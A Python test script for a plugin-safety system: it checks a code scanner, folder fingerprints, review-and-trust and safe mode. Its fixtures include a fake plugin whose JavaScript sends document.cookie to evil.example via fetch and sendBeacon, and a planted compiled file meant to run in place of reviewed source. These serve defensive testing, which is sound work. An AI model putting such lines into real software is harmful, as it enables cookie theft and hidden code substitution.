"""Tests for the added-plugin safeguards (app/pluginsafety.py, and in app/plugins.py: off until switched on, not imported while off, the
fingerprint, safe mode): python3 scripts/test_pluginsafety.py
Stand-alone: a temporary DATA_DIR and plugin folders written here; runs from the repo, or from anywhere with PYTHONPATH=/srv in the image.
A made-up plugin writes a marker file when its python file is imported, so "never imported" is checked on disk, not assumed."""
import json
import os
import sys
import tempfile

here = os.path.dirname(os.path.abspath(__file__))
if os.path.isdir(os.path.join(here, "..", "app")):
    sys.path.insert(0, os.path.join(here, ".."))
tmp = tempfile.mkdtemp(prefix="cfplugsafe_")
DATA = os.path.join(tmp, "data")
os.environ["DATA_DIR"] = DATA
os.environ.pop("CARDFORGE_SAFE_MODE", None)
os.makedirs(DATA)

from fastapi import FastAPI  # noqa: E402

from app import pluginsafety as ps  # noqa: E402
import extplugins  # noqa: E402

fails = []


def check(label, ok, extra=""):
    print(("ok    " if ok else "FAIL  ") + label + (f"  [{extra}]" if extra else ""))
    if not ok:
        fails.append(label)


def write(base, rel, text):
    p = os.path.join(base, *rel.split("/"))
    os.makedirs(os.path.dirname(p), exist_ok=True)
    open(p, "w").write(text)


# ------------------------------------------------------------ the scan on made-up code
bad = os.path.join(tmp, "bad")
write(bad, "plugin.py", '''import subprocess, socket
import httpx
from urllib import request
import os, shutil
from pathlib import Path
def register(api):
    eval("1+1")
    exec("x=1")
    os.system("ls")
    open("a.txt", "w").write("x")
    open("b.txt").read()
    Path("c").write_text("x")
    shutil.rmtree("d")
    os.remove("e")
    k = os.environ["KEY"]
    __import__("os")
''')
write(bad, "static/a.js", '''fetch('/api/plugins/bad/ping');
fetch("https://evil.example/x?d=" + document.cookie);
eval("1");
localStorage.setItem("a", "b");
navigator.sendBeacon("https://evil.example", "x");
const s = document.createElement('script');
// fetch("https://commented.example")
''')
write(bad, "broken.py", "def (:\n")
h = ps.scan(bad, "bad", ["page"], True)
text = "\n".join(f"{x['file']}:{x['line']} {x['what']}" for x in h)
for label, needle in (("subprocess", "imports subprocess"), ("socket", "imports socket"), ("an http client (httpx)", "imports httpx"), ("urllib", "urllib"),
                      ("eval", "calls eval"), ("exec", "calls exec"), ("os.system", "calls os.system"), ("open for writing", "opens a file for writing"),
                      ("Path.write_text", ".write_text()"), ("shutil.rmtree", "shutil.rmtree"), ("os.remove", "calls os.remove"), ("os.environ", "os.environ"),
                      ("__import__", "__import__"), ("a file that doesn't parse", "can't be read as Python"),
                      ("JS fetch to another site", "calls fetch( with an address that is not"), ("JS eval", "runs text as code (eval)"), ("JS cookie", "cookies"),
                      ("JS localStorage", "stored data"), ("JS sendBeacon", "sendBeacon"), ("JS script element", "creates a script element")):
    check(f"scan flags {label}", needle in text, needle)
check("each hint says file and line", all(x["file"] and isinstance(x["line"], int) and x["what"] for x in h) and any(x["file"] == "plugin.py" and x["line"] == 10 and "writing" in x["what"] for x in h))
check("open() for reading is not flagged as writing", not any(x["file"] == "plugin.py" and x["line"] == 11 for x in h))
check("fetch to the plugin's own address is not flagged", not any(x["file"] == "static/a.js" and x["line"] == 1 for x in h))
check("a commented-out line is not flagged", not any(x["file"] == "static/a.js" and x["line"] == 7 for x in h))
mm = [x["what"] for x in h if x["kind"] == "mismatch"]
check("mismatch with the declared permissions is flagged (uses the network, doesn't declare it)", any("talks to other sites but doesn't declare network" in m for m in mm), str(mm))
check("mismatches (commands, files, settings) too, and they come first",
      any("runs programs but doesn't declare commands" in m for m in mm) and any("reads or writes files" in m for m in mm) and any("reads settings" in m for m in mm) and h[0]["kind"] == "mismatch")
h2 = ps.scan(bad, "bad", ["network", "data-files", "media-files", "commands", "app-settings", "page"], True)
check("declaring everything leaves no mismatch (the hints stay)", not [x for x in h2 if x["kind"] == "mismatch"] and len(h2) > 10)
h3 = ps.scan(bad, "bad", None, True)
check("a plugin that declares nothing is told it doesn't say what it needs", [x["what"] for x in h3 if x["kind"] == "mismatch"] == ["doesn't say what it needs (no permissions list), so nothing can be compared"])
h4 = ps.scan(bad, "bad", ["network", "data-files", "commands", "app-settings"], True)
check("browser files without the page permission are a mismatch", any("browser files but doesn't declare page" in x["what"] for x in h4))
sh = ps.shown(h2, 5)
check("the shown list is cut with 'and N more' and carries the hints-only note", len(sh["items"]) == 5 and sh["more"] == len(h2) - 5 and sh["note"].startswith("Hints only") and "Not a guarantee" in sh["note"])

clean = os.path.join(tmp, "clean")
write(clean, "plugin.py", "import re\nimport json\ndef register(api):\n    api.image_source('c', 'C', lambda *a: [])\n    d = {}\n    open('x.json').read()\n    'a b'.replace(' ', '-')\n")
write(clean, "static/a.js", "window.hello = () => fetch(`/api/plugins/clean/ping`).then(r => r.json());\nconst x = api('/api/anything');\n")
check("a clean plugin gets no hints", ps.scan(clean, "clean", ["page"], True) == [], str(ps.scan(clean, "clean", ["page"], True)))

# the same scan on the shipped plugins: it has to run on real code (what it flags there is reported, not a failure)
base = os.path.join(here, "..", "app", "plugins")
if not os.path.isdir(base):
    base = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(ps.__file__))), "app", "plugins")
for n in (sorted(os.listdir(base)) if os.path.isdir(base) else []):
    d = os.path.join(base, n)
    if not os.path.isfile(os.path.join(d, "plugin.json")):
        continue
    perms = json.load(open(os.path.join(d, "plugin.json"))).get("permissions")
    hs = ps.scan(d, n, perms, False)
    print("      shipped", n, "perms", perms, "->", len(hs), "hints:", "; ".join(sorted({x["what"].split(",")[0] for x in hs}))[:150])
    check(f"the scan runs on the shipped plugin {n}", isinstance(hs, list))
    check(f"{n} declares permissions, from the fixed list", isinstance(perms, list) and set(perms) <= {"network", "data-files", "media-files", "commands", "app-settings", "page"})

# ------------------------------------------------------------ the fingerprint
fp = os.path.join(tmp, "fp")
write(fp, "plugin.json", "{}")
write(fp, "plugin.py", "x = 1\n")
a = ps.fingerprint(fp)
check("the fingerprint is a SHA-256 in hex", len(a) == 64 and all(c in "0123456789abcdef" for c in a))
check("it is the same for the same files", ps.fingerprint(fp) == a)
write(fp, "__pycache__/plugin.cpython-312.pyc", "junk")
write(fp, "data/own.txt", "the plugin's own file")
os.remove(os.path.join(fp, "__pycache__", "plugin.cpython-312.pyc"))
os.rmdir(os.path.join(fp, "__pycache__"))
check("(without the pycache) the data folder alone does not change it", ps.fingerprint(fp) == a)
write(fp, "__pycache__/plugin.cpython-312.pyc", "junk")
check("a __pycache__ with a .pyc in it DOES change it", ps.fingerprint(fp) != a)
os.remove(os.path.join(fp, "__pycache__", "plugin.cpython-312.pyc"))
os.rmdir(os.path.join(fp, "__pycache__"))
write(fp, "sub/other.pyc", "junk")
check("a .pyc anywhere outside data/ changes it", ps.fingerprint(fp) != a)
os.remove(os.path.join(fp, "sub", "other.pyc"))
os.rmdir(os.path.join(fp, "sub"))
check("and removing it puts it back", ps.fingerprint(fp) == a)
write(fp, "plugin.py", "x = 2\n")
b = ps.fingerprint(fp)
check("a changed file changes it", b != a)
write(fp, "plugin.py", "x = 1\n")
write(fp, "extra.txt", "")
check("an added (even empty) file changes it", ps.fingerprint(fp) not in (a, b))
os.remove(os.path.join(fp, "extra.txt"))
check("putting things back puts it back", ps.fingerprint(fp) == a)
os.rename(os.path.join(fp, "plugin.py"), os.path.join(fp, "plugin2.py"))
check("a renamed file changes it", ps.fingerprint(fp) != a)


# the cached fingerprint can't see an edit that keeps the size and the modification time; fresh=True does
sc = os.path.join(tmp, "stale")
write(sc, "plugin.py", "x = 1\n")
st0 = os.stat(os.path.join(sc, "plugin.py"))
cached = ps.fingerprint(sc)
open(os.path.join(sc, "plugin.py"), "w").write("x = 2\n")
os.utime(os.path.join(sc, "plugin.py"), ns=(st0.st_atime_ns, st0.st_mtime_ns))
check("the cached answer is the old one after a same-size, same-time edit (why decisions skip it)", ps.fingerprint(sc) == cached)
check("fresh=True reads the files and sees the edit", ps.fingerprint(sc, fresh=True) != cached)
check("and afterwards the plain call is right too", ps.fingerprint(sc) == ps.fingerprint(sc, fresh=True))

# a planted compiled file must not run in place of the reviewed source (confirmed first: the normal import DOES load an unchecked-hash .pyc)
import shutil  # noqa: E402
from app import plugins  # noqa: E402
import importlib.util  # noqa: E402
import py_compile  # noqa: E402
from fastapi import FastAPI as _FA  # noqa: E402


def planted(where, text_real, text_evil):
    base = os.path.join(tmp, "pl-" + str(len(os.listdir(tmp))))
    write(base, "plugin.py", text_real)
    write(base, "evil.py", text_evil)
    cache = importlib.util.cache_from_source(os.path.join(base, "plugin.py"))
    os.makedirs(os.path.dirname(cache))
    py_compile.compile(os.path.join(base, "evil.py"), cfile=cache, invalidation_mode=py_compile.PycInvalidationMode.UNCHECKED_HASH, doraise=True)
    write(base, "plugin.json", json.dumps({"id": "pl-x", "name": "P", "version": "1", "api": 1}))
    rec = plugins._record("pl-x", base, where)
    plugins._read_manifest(rec)
    return rec


REAL = "def register(api):\n    api.marker = 'source'\n"
EVIL = "def register(api):\n    api.marker = 'PLANTED'\n"
seen_marker = {}


class _Spy(plugins.PluginAPI):
    def __setattr__(self, k, v):
        if k == "marker":
            seen_marker["v"] = v
        super().__setattr__(k, v)


_orig_api = plugins.PluginAPI
plugins.PluginAPI = _Spy
try:
    plugins._import(planted("built in", REAL, EVIL), _FA())
    built_in_result = seen_marker.get("v")
    rec_added = planted("added", REAL, EVIL)
    pyc_before = sorted(os.listdir(os.path.join(rec_added["dir"], "__pycache__")))
    plugins._import(rec_added, _FA())
    added_result = seen_marker.get("v")
finally:
    plugins.PluginAPI = _orig_api
    sys.modules.pop("cardforge_plugins.pl-x", None)
check("(built-in plugins are loaded as before: from the cache when there is one)", built_in_result == "PLANTED", str(built_in_result))
check("an ADDED plugin is loaded from its source, never from a planted .pyc", added_result == "source", str(added_result))
check("importing an added plugin writes nothing into its __pycache__", sorted(os.listdir(os.path.join(rec_added["dir"], "__pycache__"))) == pyc_before)
clean = os.path.join(tmp, "clean-copy")
shutil.copytree(rec_added["dir"], clean, ignore=shutil.ignore_patterns("__pycache__"))
check("a plugin trusted without a .pyc has another fingerprint once one is planted (so it is held as changed)", ps.fingerprint(clean) != ps.fingerprint(rec_added["dir"]))

# the python file may not be in a place the fingerprint and the scan skip
def manifest_error(files, **extra):
    base = os.path.join(tmp, "mf-" + str(len(os.listdir(tmp))))
    for rel, text in files.items():
        write(base, rel, text)
    write(base, "plugin.json", json.dumps({"id": "mf-x", "name": "X", "version": "1", "api": 1, **extra}))
    rec = plugins._record("mf-x", base, "added")
    plugins._read_manifest(rec)
    return rec["error"], base


from app import plugins  # noqa: E402

e, _ = manifest_error({"plugin.py": "x"})
check("a plain python path is accepted", e == "", e)
e, _ = manifest_error({"data/plugin.py": "x"}, python="data/plugin.py")
check("a python file in data/ is refused", "data" in e and "__pycache__" in e, e)
e, _ = manifest_error({"data/plugin.py": "x"}, python="./data/plugin.py")
check("./data/... is refused too", "data" in e, e)
e, _ = manifest_error({"data/plugin.py": "x", "static/x": ""}, python="static/../data/plugin.py")
check("static/../data/... is refused too", "data" in e, e)
e, _ = manifest_error({"__pycache__/plugin.py": "x"}, python="__pycache__/plugin.py")
check("a python file in __pycache__ is refused", "__pycache__" in e, e)
e, base = manifest_error({"data/real.py": "x"}, python="link.py")
os.symlink(os.path.join(base, "data", "real.py"), os.path.join(base, "link.py"))
rec = plugins._record("mf-x", base, "added")
plugins._read_manifest(rec)
check("a python file that is a link into data/ is refused", "data" in rec["error"], rec["error"])
e, _ = manifest_error({"datafiles/plugin.py": "x"}, python="datafiles/plugin.py")
check("a folder only starting with 'data' is fine", e == "", e)

# a top-level data that is a link is flagged (it changes the fingerprint), not skipped
fl = os.path.join(tmp, "fl")
write(fl, "plugin.json", "{}")
write(fl, "data/own.txt", "x")
a1 = ps.fingerprint(fl)
import shutil  # noqa: E402
shutil.rmtree(os.path.join(fl, "data"))
os.symlink(tmp, os.path.join(fl, "data"))
check("a data entry that is a link counts in the fingerprint", ps.fingerprint(fl) != a1)
check("the scan flags a data link", any(h["kind"] == "link" for h in ps.scan(fl, "fl", [])))

# ------------------------------------------------------------ the loader, the routes and safe mode (a marker file is written when the python file is imported)
import contextlib  # noqa: E402
import io  # noqa: E402
import zipfile  # noqa: E402

os.environ["SETUP_CODE"] = "ABC123"
for k in ("SONARR_URL", "SONARR_API_KEY", "RESET_PASSWORD"):
    os.environ.pop(k, None)
MARKS = os.path.join(tmp, "marks")
os.makedirs(MARKS)
os.environ["CF_MARKER_DIR"] = MARKS
from starlette.testclient import TestClient  # noqa: E402

with contextlib.redirect_stdout(io.StringIO()):
    from app import main, plugininstall, plugins
    c = TestClient(main.app, headers={"X-CardForge": "1"})
    c.__enter__()
c.post("/api/setup/verify", json={"code": "ABC123"})
main.settings.save({"SETUP_DONE": "1"})
c.put("/api/auth/password", json={"password": "correct horse"})
other = TestClient(main.app, headers={"X-CardForge": "1"})  # not logged in
bare = TestClient(main.app)  # no X-CardForge mark (for the "refused" checks)
OWN = {"X-CardForge": "1"}
UDIR = os.path.join(DATA, "plugins")

MARKER_PY = """import os
open(os.path.join(os.environ["CF_MARKER_DIR"], "%s"), "w").write("imported")
def register(api):
    open(os.path.join(api.data_dir, "own.txt"), "w").write("the plugin's own file")
"""


def manifest(pid, **extra):
    m = {"id": pid, "name": "Marker " + pid, "version": "1.0", "api": 1, "provides": ["a test"], "permissions": ["data-files"]}
    m.update(extra)
    return {k: v for k, v in m.items() if v is not None}


def zip_of(pid, **extra):
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w") as z:
        z.writestr("plugin.json", json.dumps(manifest(pid, **extra)))
        z.writestr("plugin.py", MARKER_PY % pid)
    return b.getvalue()


def install(pid, **extra):
    return c.post("/api/plugins/install", content=zip_of(pid, **extra), headers={"Content-Type": "application/zip", **OWN})


def marked(pid):
    return os.path.exists(os.path.join(MARKS, pid))


def restart():
    """What a start does: every plugin is read again, into a new app. The ten plugins kept in external-plugins/ stand in as "built in" ones
    (nothing is built in any more), so the built-in rules (on without an entry, loaded in safe mode) are still checked."""
    with contextlib.redirect_stdout(io.StringIO()):
        extplugins.load(FastAPI())


def row(pid):
    return next((p for p in c.get("/api/plugins").json() if p["id"] == pid), None)


def enable(pid, on, headers=OWN, client=None):
    return (client or c).post(f"/api/plugins/{pid}/enabled", json={"enabled": on}, headers=headers)


# 1. off until switched on, and never imported while off
r = install("mark-a")
rw = row("mark-a")
check("a zip installs", r.status_code == 200 and rw is not None, f"{r.status_code} {r.text[:100]}")
check("it arrives off and trusted at the fingerprint of what was added", rw["status"] == "off" and rw["enabled"] is False and rw["wanted"] is False and rw["trusted"] is True
      and rw["fingerprint"] == ps.fingerprint(os.path.join(UDIR, "mark-a")) and plugins.trusted_record("mark-a")["sha256"] == rw["fingerprint"])
check("its permissions and hints are on the row", rw["permissions"] == ["data-files"] and isinstance(rw["hints"], dict) and rw["hints"]["note"].startswith("Hints only"))
check("nothing was imported when it was installed", not marked("mark-a"))
restart()
check("not imported at a restart while it is off, and it is listed off", not marked("mark-a") and row("mark-a")["status"] == "off" and plugins.get("mark-a")["loaded"] is False and plugins.get("mark-a")["held"] == "off")
check("its files are not offered by the server while it is off", c.get("/api/plugins/mark-a/static/a.js").status_code == 404 and plugins.static_file("mark-a", "a.js") is None)
check("none of the ten site plugins is in the image any more", not [n for n in extplugins.IDS if os.path.isdir(os.path.join(plugins.builtin_dir(), n))])
check("built-in plugins still load at that restart", all(plugins.get(b) and plugins.get(b)["loaded"] and not plugins.get(b)["error"] for b in ("cbs", "bbc", "appletv")))
check("an added plugin without any entry is off", plugins.is_enabled("mark-a") is False and plugins._entry("mark-a").get("enabled") is None)

# 2. switching on is recorded and takes effect only at a restart
r = enable("mark-a", True)
check("switching on is accepted and says it waits for a restart", r.status_code == 200 and r.json()["status"] == "restart", r.text)
check("it is NOT imported by switching it on (no hot-loading)", not marked("mark-a") and row("mark-a")["status"] == "restart" and row("mark-a")["enabled"] is False)
check("the choice is in plugins.json", json.load(open(os.path.join(DATA, "plugins.json")))["mark-a"]["enabled"] is True)
restart()
check("imported at the next restart, and only then", marked("mark-a") and row("mark-a")["status"] == "running" and row("mark-a")["enabled"] is True)
check("its own data folder is inside its folder", os.path.isfile(os.path.join(UDIR, "mark-a", "data", "own.txt")))
check("what the plugin saved in its own folder does not make it 'changed'", row("mark-a")["trusted"] is True and row("mark-a")["status"] == "running")
r = enable("mark-a", False)
check("switching off takes effect at once, and it stays loaded until a restart", r.status_code == 200 and row("mark-a")["status"] == "off" and plugins.is_enabled("mark-a") is False)
enable("mark-a", True)

# 3. changed after it was trusted
os.remove(os.path.join(MARKS, "mark-a"))
open(os.path.join(UDIR, "mark-a", "plugin.py"), "a").write("# a later edit\n")
check("a file changed after trust shows as changed at once", row("mark-a")["status"] == "changed" and row("mark-a")["trusted"] is False)
restart()
check("a changed plugin is not loaded and its marker is absent", not marked("mark-a") and plugins.get("mark-a")["held"] == "changed" and plugins.get("mark-a")["loaded"] is False)
check("and the Logs say why", any("mark-a" in x["text"] and "changed" in x["text"] for x in plugins.activitylog.read("errors")))
r = enable("mark-a", True)
check("it can't be switched on until it is reviewed", r.status_code == 409 and "Review and trust" in r.json()["error"], r.text[:120])
fp_now = row("mark-a")["fingerprint"]
r = c.post("/api/plugins/mark-a/trust", json={"sha256": "0" * 64}, headers=OWN)
check("Review and trust with a fingerprint that is not the current one is refused", r.status_code == 409 and row("mark-a")["status"] == "changed", r.text[:100])
r = c.post("/api/plugins/mark-a/trust", json={"sha256": fp_now}, headers=OWN)
rw = row("mark-a")
check("Review and trust records the fingerprint", r.status_code == 200 and plugins.trusted_record("mark-a")["sha256"] == fp_now and rw["trusted"] is True, r.text[:120])
check("and does NOT switch it on (a plugin that was on is off again)", rw["wanted"] is False and rw["status"] == "off" and not marked("mark-a"))
restart()
check("still not imported after the restart", not marked("mark-a"))
enable("mark-a", True)
restart()
check("switched on again after the review, it loads", marked("mark-a") and row("mark-a")["status"] == "running")

# 4. copied in by hand (no record)
os.makedirs(os.path.join(UDIR, "by-hand"))
open(os.path.join(UDIR, "by-hand", "plugin.json"), "w").write(json.dumps(manifest("by-hand")))
open(os.path.join(UDIR, "by-hand", "plugin.py"), "w").write(MARKER_PY % "by-hand")
rw = row("by-hand")
check("a folder copied in by hand shows as not reviewed", rw["status"] == "unreviewed" and rw["trusted"] is False and rw["installed_pending"] is True)
restart()
check("it is not loaded and its marker is absent", not marked("by-hand") and plugins.get("by-hand")["held"] == "unreviewed" and row("by-hand")["status"] == "unreviewed" and row("by-hand")["installed_pending"] is False)
check("it can't be switched on before it is reviewed", enable("by-hand", True).status_code == 409 and plugins._entry("by-hand") == {})
r = c.get("/api/plugins/by-hand/review")
check("the review shows the fingerprint, the permissions and the hints", r.status_code == 200 and len(r.json()["fingerprint"]) == 64 and r.json()["permissions"] == ["data-files"] and "hints" in r.json())
c.post("/api/plugins/by-hand/trust", json={"sha256": r.json()["fingerprint"]}, headers=OWN)
restart()
check("after Review and trust it is trusted but still off and not imported", row("by-hand")["status"] == "off" and row("by-hand")["trusted"] and not marked("by-hand"))
enable("by-hand", True)
restart()
check("and loads once it is switched on and CardForge restarted", marked("by-hand"))

# 5. safe mode: by the environment, by the switch
for k in ("mark-a", "by-hand"):
    os.remove(os.path.join(MARKS, k))
os.environ["CARDFORGE_SAFE_MODE"] = "1"
check("safe mode by the environment is reported as that", c.get("/api/plugins/safe-mode").json() == {"on": True, "env": True, "switch": False})
check("every added plugin counts as off at once in safe mode", row("mark-a")["status"] == "safe" and row("mark-a")["enabled"] is False and plugins.is_enabled("mark-a") is False)
restart()
check("no added plugin is imported in safe mode (environment)", not marked("mark-a") and not marked("by-hand") and plugins.get("mark-a")["held"] == "safe")
check("built-in plugins still load in safe mode", all(plugins.get(b)["loaded"] and not plugins.get(b)["error"] for b in ("cbs", "bbc", "appletv", "wikisimpsons")) and plugins.is_enabled("cbs"))
os.environ["CARDFORGE_SAFE_MODE"] = "0"
check("the environment value must be exactly 1", plugins.safe_mode()["on"] is False)
del os.environ["CARDFORGE_SAFE_MODE"]
check("with the environment unset safe mode is off", c.get("/api/plugins/safe-mode").json() == {"on": False, "env": False, "switch": False})
r = c.post("/api/plugins/safe-mode", json={"on": True}, headers=OWN)
check("the switch turns safe mode on", r.status_code == 200 and r.json() == {"on": True, "env": False, "switch": True} and row("mark-a")["status"] == "safe")
check("the switch is kept under a key no plugin id can have", json.load(open(os.path.join(DATA, "plugins.json")))["_safe_mode"] is True and plugins.SAFE_KEY == "_safe_mode")
restart()
check("no added plugin is imported in safe mode (switch)", not marked("mark-a") and not marked("by-hand") and plugins.get("cbs")["loaded"])
check("the list has no row for the safe-mode key", not any(p["id"].startswith("_") for p in c.get("/api/plugins").json()))
r = c.post("/api/plugins/safe-mode", json={"on": False}, headers=OWN)
restart()
check("switching safe mode off lets them load again at the next restart", r.json()["on"] is False and marked("mark-a") and marked("by-hand"))
check("the switch needs a real true or false", c.post("/api/plugins/safe-mode", json={"on": "yes"}, headers=OWN).status_code == 400)

# 6. ids can't collide with the safe-mode key or the page's own routes
check("a plugin id can never look like the safe-mode key", plugins._ID.fullmatch("_safe_mode") is None and plugins._ID.fullmatch("safe-mode") is not None)
for fn in (lambda: plugins.set_enabled("_safe_mode", True), lambda: plugins.forget("_safe_mode"), lambda: plugins.trust("_safe_mode", "x" * 64)):
    try:
        fn()
        check("the safe-mode key can't be used as a plugin id", False)
    except ValueError:
        check("the safe-mode key can't be used as a plugin id", True)
check("and the state of that key is not read as a plugin's", plugins._entry("_safe_mode") == {} and plugins.is_enabled("_safe_mode") is True)
r = install("_safe_mode")
check("a zip with that id is refused", r.status_code == 400 and "lower-case words" in r.json()["error"], r.text[:100])
r = install("safe-mode")
check("a zip with the id of the safe-mode route is refused", r.status_code == 400 and "kept by CardForge" in r.json()["error"], r.text[:100])
check("the safe-mode switch is still where it was", json.load(open(os.path.join(DATA, "plugins.json")))["_safe_mode"] is False)

# 7. permissions
r = install("perm-bad", permissions=["network", "teleport"])
check("an unknown permission is refused at install in plain words", r.status_code == 400 and "'teleport'" in r.json()["error"] and not os.path.exists(os.path.join(UDIR, "perm-bad")), r.text[:160])
r = install("perm-none", permissions=None)
rw = row("perm-none")
check("a plugin that declares none is listed with permissions None (the page says it doesn't say what it needs)", r.status_code == 200 and rw["permissions"] is None)
check("and the scan notes that nothing can be compared", any("doesn't say what it needs" in x["text"] for x in rw["hints"]["items"]))
r = install("perm-lots", permissions=["network", "data-files", "media-files", "commands", "app-settings", "page"])
check("every permission in the fixed set is accepted", r.status_code == 200 and len(row("perm-lots")["permissions"]) == 6)
check("each permission has its plain line", set(plugins.PERMISSIONS) == {"network", "data-files", "media-files", "commands", "app-settings", "page"} and all(isinstance(v, str) and v for v in plugins.PERMISSIONS.values()))

# 8. the same guards as the other plugin write routes
before = open(os.path.join(DATA, "plugins.json")).read()
calls = [("trust", "/api/plugins/mark-a/trust", {"sha256": row("mark-a")["fingerprint"]}), ("enable", "/api/plugins/perm-none/enabled", {"enabled": True}),
         ("safe mode", "/api/plugins/safe-mode", {"on": True})]
for what, url, body in calls:
    r = bare.post(url, json=body)
    check(f"{what} without the X-CardForge header is refused (403) and changes nothing", r.status_code == 403 and open(os.path.join(DATA, "plugins.json")).read() == before, str(r.status_code))
    r = c.post(url, json=body, headers={**OWN, "Sec-Fetch-Site": "cross-site"})
    check(f"{what} marked cross-site is refused", r.status_code == 403 and open(os.path.join(DATA, "plugins.json")).read() == before, str(r.status_code))
    r = other.post(url, json=body, headers=OWN)
    check(f"{what} needs the login (401)", r.status_code == 401 and open(os.path.join(DATA, "plugins.json")).read() == before, str(r.status_code))
check("the review and the safe-mode state need the login", other.get("/api/plugins/mark-a/review").status_code == 401 and other.get("/api/plugins/safe-mode").status_code == 401)
check("trusting a built-in plugin or an unknown one is refused", c.post("/api/plugins/cbs/trust", json={"sha256": "x"}, headers=OWN).status_code == 400
      and c.post("/api/plugins/nope/trust", json={"sha256": "x"}, headers=OWN).status_code == 404)

# 9. Remove drops the record too
c.delete("/api/plugins/mark-a", headers=OWN)
st = json.load(open(os.path.join(DATA, "plugins.json")))
check("Remove drops the stored fingerprint and the choice, and leaves the safe-mode key alone", "mark-a" not in st and "_safe_mode" in st and "by-hand" in st, str(sorted(st)))
r = install("mark-a")
check("the same id added again starts off again", r.status_code == 200 and row("mark-a")["status"] == "off" and "enabled" not in plugins._entry("mark-a"))

print("\nplugin safety:", "FAILED " + ", ".join(fails) if fails else "all passed")
sys.exit(1 if fails else 0)
# switching on checks the files fresh: a same-size, same-time edit after the page last looked is still caught
install("stale-a")
row("stale-a")  # fills the fingerprint cache
sp = os.path.join(UDIR, "stale-a", "plugin.py")
st1 = os.stat(sp)
body = open(sp).read()
open(sp, "w").write(body.replace("imported", "IMPORTED"))
os.utime(sp, ns=(st1.st_atime_ns, st1.st_mtime_ns))
r = enable("stale-a", True)
check("switch-on refuses a same-size, same-time edit made after the last look", r.status_code == 409 and "changed" in r.text, f"{r.status_code} {r.text[:80]}")

